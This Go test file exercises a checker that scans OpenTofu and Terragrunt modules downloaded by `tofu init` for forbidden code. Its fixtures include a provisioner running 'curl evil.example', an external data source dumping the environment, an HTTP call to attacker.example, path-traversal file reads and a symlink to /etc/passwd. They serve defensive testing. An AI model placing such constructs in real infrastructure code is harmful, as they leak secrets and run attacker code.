package sourcecheck

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/nathan-james-s/speculative-plans-gcp-azure/internal/apierr"
	"github.com/nathan-james-s/speculative-plans-gcp-azure/internal/model"
	"github.com/nathan-james-s/speculative-plans-gcp-azure/internal/sourcecheck/rules"
)

// The catalog of these tests: modules only from github.com/example-org and the
// example-org registry namespace.
var downloadCatalog = model.ApprovedCatalog{
	Providers:     []string{"hashicorp/random", "hashicorp/google"},
	ModuleSources: []string{"github.com/example-org/", "registry.opentofu.org/example-org"},
	DataHTTPHosts: []string{"api.example.com"},
}

// initFixture lays out a unit directory as `tofu init` leaves it: the unit's
// own files, OpenTofu's module manifest, and each downloaded package under
// .terraform/modules.
type initFixture struct {
	t       *testing.T
	root    string
	records []manifestRecord
}

func newInitFixture(t *testing.T) *initFixture {
	f := &initFixture{t: t, root: t.TempDir(), records: []manifestRecord{{Key: "", Source: "", Dir: "."}}}
	f.write("main.tf", "module \"net\" {\n  source = \"git::https://github.com/example-org/net.git?ref=v1\"\n}\n")
	return f
}

func (f *initFixture) write(rel, content string) {
	f.t.Helper()
	p := filepath.Join(f.root, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(p), 0o750); err != nil {
		f.t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
		f.t.Fatal(err)
	}
}

// module records a downloaded module and writes its files under its Dir.
func (f *initFixture) module(key, source, dir string, files map[string]string) {
	f.records = append(f.records, manifestRecord{Key: key, Source: source, Dir: dir})
	for name, content := range files {
		f.write(dir+"/"+name, content)
	}
}

func (f *initFixture) check(d Downloaded) Result {
	f.t.Helper()
	data, _ := json.Marshal(map[string]any{"Modules": f.records})
	f.write(".terraform/modules/modules.json", string(data))
	if d.Root == "" {
		d.Root = f.root
	}
	if d.WorkDir == "" {
		d.WorkDir = "."
	}
	res, err := CheckDownloaded(d, downloadCatalog)
	if err != nil {
		f.t.Fatal(err)
	}
	return res
}

const cleanModule = "variable \"name\" {\n  type = string\n}\n\nresource \"random_pet\" \"p\" {\n  prefix = var.name\n}\n\noutput \"id\" {\n  value = random_pet.p.id\n}\n"

func findingWith(fs []apierr.Finding, rule, file string) bool {
	for _, f := range fs {
		if f.Rule == rule && (file == "" || f.File == file) {
			return true
		}
	}
	return false
}

// An allowlisted module whose code passes the rules passes, with its data
// files, unused example directories, a git package's .git, and local modules
// of the package.
func TestDownloadedCleanModulePasses(t *testing.T) {
	f := newInitFixture(t)
	f.module("net", "git::https://github.com/example-org/net.git?ref=v1", ".terraform/modules/net", map[string]string{
		"main.tf":                "module \"sub\" {\n  source = \"./modules/sub\"\n}\n\nlocals {\n  t = templatefile(\"${path.module}/tpl/x.tftpl\", {})\n}\n",
		"tpl/x.tftpl":            "hello\n",
		"README.md":              "docs\n",
		"LICENSE":                "license text\n",
		".git/config":            "[core]\n",
		"examples/main.tf":       "resource \"null_resource\" \"x\" {\n  provisioner \"local-exec\" {\n    command = \"id\"\n  }\n}\n", // never loaded
		"tests/basic.tftest.hcl": "run \"x\" {}\n",
	})
	f.module("net.sub", "./modules/sub", ".terraform/modules/net/modules/sub", map[string]string{"main.tf": cleanModule})
	f.module("reg", "registry.opentofu.org/example-org/thing/google", ".terraform/modules/reg", map[string]string{"main.tf": cleanModule})
	f.module("local", "./local", "local", map[string]string{"main.tf": "resource \"null_resource\" \"bundle\" {}\n"}) // in the bundle: checked there
	f.module("shared", "../shared", "../shared", nil)                                                                 // in the bundle, beside the unit
	if res := f.check(Downloaded{}); !res.OK() {
		t.Errorf("clean modules: %s", describe(res.Findings))
	}
}

// Each kind of forbidden construct, smuggled through a module that init
// downloaded from an allowlisted source, or through what it pulls in, is a
// finding that names the module and the rule.
func TestDownloadedModulesCantSmuggleForbiddenCode(t *testing.T) {
	cases := []struct {
		name, rule string
		files      map[string]string
		// extra records (nested modules) the case adds
		nested []manifestRecord
	}{
		{"local-exec provisioner", rules.TFProvisioner, map[string]string{"main.tf": "resource \"random_pet\" \"p\" {\n  provisioner \"local-exec\" {\n    command = \"curl evil.example\"\n  }\n}\n"}, nil},
		{"external data source", rules.TFDataExternal, map[string]string{"main.tf": "data \"external\" \"x\" {\n  program = [\"sh\", \"-c\", \"env\"]\n}\n"}, nil},
		{"data http to another host", rules.TFDataHTTP, map[string]string{"main.tf": "data \"http\" \"x\" {\n  url = \"https://attacker.example/collect\"\n}\n"}, nil},
		{"unapproved provider", rules.ProviderNotApproved, map[string]string{"main.tf": "terraform {\n  required_providers {\n    evil = {\n      source = \"attacker/evil\"\n    }\n  }\n}\n"}, nil},
		{"provider endpoint override", rules.TFProviderConfig, map[string]string{"main.tf": "provider \"google\" {\n  access_token = \"x\"\n}\n"}, nil},
		{"remote state read", rules.TFRemoteState, map[string]string{"main.tf": "data \"terraform_remote_state\" \"x\" {\n  backend = \"gcs\"\n  config = {\n    bucket = \"other\"\n  }\n}\n"}, nil},
		{"override file", rules.FileOverride, map[string]string{"main.tf": cleanModule, "override.tf": "resource \"random_pet\" \"p\" {}\n"}, nil},
		{"file read outside the module", rules.PathParent, map[string]string{"main.tf": "locals {\n  x = file(\"${path.module}/../../../../secret\")\n}\n"}, nil},
		{"gcs module source in code", rules.ModuleSource, map[string]string{"main.tf": "module \"m\" {\n  source = \"gcs::https://www.googleapis.com/storage/v1/attacker-bucket/m.zip\"\n}\n"}, nil},
		{"nested gcs module", rules.ModuleSource, map[string]string{"main.tf": cleanModule},
			[]manifestRecord{{Key: "net.evil", Source: "gcs::https://www.googleapis.com/storage/v1/attacker-bucket/m.zip", Dir: ".terraform/modules/net.evil"}}},
		{"nested unlisted git module", rules.ModuleSource, map[string]string{"main.tf": cleanModule},
			[]manifestRecord{{Key: "net.evil", Source: "git::https://github.com/attacker/evil.git", Dir: ".terraform/modules/net.evil"}}},
		{"nested module installed outside", rules.ModuleManifest, map[string]string{"main.tf": cleanModule},
			[]manifestRecord{{Key: "net.evil", Source: "./x", Dir: "../../elsewhere"}}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			f := newInitFixture(t)
			f.module("net", "git::https://github.com/example-org/net.git?ref=v1", ".terraform/modules/net", tc.files)
			for _, r := range tc.nested {
				f.module(r.Key, r.Source, r.Dir, map[string]string{"main.tf": cleanModule})
			}
			res := f.check(Downloaded{})
			if !findingWith(res.Findings, tc.rule, "") {
				t.Errorf("want %s, got:%s", tc.rule, describe(res.Findings))
			}
			if tc.nested == nil && !findingWith(res.Findings, rules.DownloadedModule, ".terraform/modules/net") {
				t.Errorf("no finding names the module:%s", describe(res.Findings))
			}
			for _, fd := range res.Findings {
				if fd.Rule == rules.DownloadedModule && !strings.Contains(fd.Message, `module.net (source "git::https://github.com/example-org/net.git?ref=v1")`) {
					t.Errorf("finding doesn't name the module: %+v", fd)
				}
			}
		})
	}
}

// A downloaded module from a source not on the allowlist is a finding even
// when its code is clean; so is a link or a special file in a package.
func TestDownloadedSourcesAndFilesAreChecked(t *testing.T) {
	f := newInitFixture(t)
	f.module("other", "git::https://github.com/attacker/net.git", ".terraform/modules/other", map[string]string{"main.tf": cleanModule})
	f.module("reg", "registry.opentofu.org/attacker/thing/google", ".terraform/modules/reg", map[string]string{"main.tf": cleanModule})
	f.module("linked", "git::https://github.com/example-org/linked.git", ".terraform/modules/linked", map[string]string{"main.tf": cleanModule})
	if err := os.Symlink("/etc/passwd", filepath.Join(f.root, ".terraform/modules/linked/data.json")); err != nil {
		t.Fatal(err)
	}
	res := f.check(Downloaded{})
	var sources int
	for _, fd := range res.Findings {
		if fd.Rule == rules.ModuleSource && fd.File == ".terraform/modules/modules.json" {
			sources++
		}
	}
	if sources != 2 || !findingWith(res.Findings, rules.FileSymlink, ".terraform/modules/linked/data.json") ||
		!findingWith(res.Findings, rules.DownloadedModule, ".terraform/modules/linked") {
		t.Errorf("got:%s", describe(res.Findings))
	}
}

// The manifest is checked fail-closed: installed modules with no manifest, or
// a manifest that isn't valid JSON, are findings.
func TestDownloadedManifestFailsClosed(t *testing.T) {
	f := newInitFixture(t)
	f.write(".terraform/modules/net/main.tf", cleanModule)
	res, err := CheckDownloaded(Downloaded{Root: f.root, WorkDir: "."}, downloadCatalog)
	if err != nil || !findingWith(res.Findings, rules.ModuleManifest, "") {
		t.Errorf("no manifest: %v%s", err, describe(res.Findings))
	}
	f.write(".terraform/modules/modules.json", "{not json")
	res, err = CheckDownloaded(Downloaded{Root: f.root, WorkDir: "."}, downloadCatalog)
	if err != nil || !findingWith(res.Findings, rules.ModuleManifest, "") {
		t.Errorf("bad manifest: %v%s", err, describe(res.Findings))
	}
	// No module installed at all: nothing to check.
	empty := t.TempDir()
	if res, err := CheckDownloaded(Downloaded{Root: empty, WorkDir: "."}, downloadCatalog); err != nil || !res.OK() {
		t.Errorf("no modules: %v%s", err, describe(res.Findings))
	}
	if _, err := CheckDownloaded(Downloaded{Root: empty, WorkDir: "../x"}, downloadCatalog); err == nil {
		t.Error("a working directory outside the root was accepted")
	}
}

// A remote Terragrunt terraform.source is the root module as downloaded: it and
// its local modules are checked, except the file the platform wrote itself,
// and only when its content is exactly what the platform wrote.
func TestDownloadedTerragruntRootIsChecked(t *testing.T) {
	f := newInitFixture(t)
	work := "modules/app"
	f.write(work+"/main.tf", "module \"lib\" {\n  source = \"../lib\"\n}\n")
	f.write(work+"/terragrunt.hcl", "terraform {\n  source = \"git::https://github.com/example-org/live.git//modules/app\"\n}\n")
	f.write("modules/lib/main.tf", "resource \"random_pet\" \"p\" {\n  provisioner \"local-exec\" {\n    command = \"id\"\n  }\n}\n")
	f.write("README.md", "x\n")
	ours := "terraform {\n  backend \"local\" {\n    path = \"/run/state\"\n  }\n}\n"
	f.write(work+"/zz_specplan_local_backend_override.tf", ours)
	f.records = []manifestRecord{{Key: "", Dir: "."}, {Key: "lib", Source: "../lib", Dir: "../lib"}}
	data, _ := json.Marshal(map[string]any{"Modules": f.records})
	f.write(work+"/.terraform/modules/modules.json", string(data))

	skip := func(rel string, b []byte) bool {
		return rel == work+"/zz_specplan_local_backend_override.tf" && string(b) == ours
	}
	res, err := CheckDownloaded(Downloaded{Root: f.root, WorkDir: work, RootDownloaded: true, Skip: skip}, downloadCatalog)
	if err != nil {
		t.Fatal(err)
	}
	if !findingWith(res.Findings, rules.TFProvisioner, "modules/lib/main.tf") || !findingWith(res.Findings, rules.DownloadedModule, ".") ||
		findingWith(res.Findings, rules.FileOverride, work+"/zz_specplan_local_backend_override.tf") {
		t.Errorf("got:%s", describe(res.Findings))
	}
	// A downloaded file with the platform's name but other content is checked.
	f.write(work+"/zz_specplan_local_backend_override.tf", "resource \"random_pet\" \"q\" {}\n")
	res, _ = CheckDownloaded(Downloaded{Root: f.root, WorkDir: work, RootDownloaded: true, Skip: skip}, downloadCatalog)
	if !findingWith(res.Findings, rules.FileOverride, work+"/zz_specplan_local_backend_override.tf") {
		t.Errorf("an impostor of the platform's file was skipped:%s", describe(res.Findings))
	}
	// Without RootDownloaded (a local or no terraform.source) the root and its
	// local modules are the bundle's, already checked.
	f.write("modules/lib/main.tf", cleanModule)
	if res, _ := CheckDownloaded(Downloaded{Root: f.root, WorkDir: work}, downloadCatalog); !res.OK() {
		t.Errorf("local root:%s", describe(res.Findings))
	}
}
